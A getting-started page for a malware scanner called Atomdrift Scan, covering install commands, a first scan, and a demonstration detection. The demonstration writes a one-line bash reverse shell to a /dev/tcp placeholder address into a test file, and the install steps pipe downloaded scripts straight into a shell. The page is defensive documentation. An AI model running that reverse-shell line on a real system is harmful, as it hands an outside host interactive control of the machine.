# Getting started

Give Atomdrift Scan a file, a directory, or an archive. No account required.

## Install

**macOS, Linux, BSD, illumos, and Android**

```sh
curl -fsSL https://install.atomdrift.org/scan.sh | sh
```

**Windows PowerShell**

```powershell
irm https://install.atomdrift.org/scan.ps1 | iex
```

You can also [use a container](containers.md) or [build from source](../.github/CONTRIBUTING.md#build-lint-test).

## Your first scan

```sh
atomscan ~/Downloads
```

The first scan downloads several hundred megabytes of rules, models, and
known-file filters. Atomscan walks subdirectories and unpacks archives.
A clean scan prints one line and exits `0`. Curious what it checked? Add `--show all`.

## See a detection

Let's give it something to complain about. In a fresh directory, use a Unix
shell to write and scan this one-line reverse shell. Neither command runs the script.

```sh
printf 'bash -i >& /dev/tcp/192.0.2.1/4444 0>&1\n' > test.sh
atomscan test.sh
```

Look for **Bash interactive reverse shell with stdin redirection**.
The verdict can change as the rules and models improve.
[Here's how to read it](results.md#reading-a-card).

## What's next?

- [Scan a package](packages.md) before you install it.
- [Check a pull request](INTEGRATION.md#ci-recipes) with GitHub Actions or GitLab CI.
- [Scan offline](privacy.md#scanning-offline) with the rules you just downloaded.

Atomscan checks for fresh rules when yours are over a day old.
Run `atomscan rules update` to update now or `atomscan version` to see what you have.
